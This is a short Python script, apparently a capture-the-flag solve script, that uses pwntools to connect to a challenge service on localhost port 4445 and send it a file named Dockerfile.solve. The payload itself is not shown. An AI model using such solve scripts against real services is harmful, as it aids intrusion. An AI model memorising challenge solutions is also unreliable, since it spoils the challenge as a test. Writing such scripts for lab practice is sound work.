#!/usr/bin/env python3
from pwn import *

HOST = "localhost"
PORT = 4445

dockerfile = open("Dockerfile.solve", "rb").read()

io = remote(HOST, PORT)
io.recvuntil(b"done:\r\n\r\n")
io.send(dockerfile + b"\x04")
io.stream()
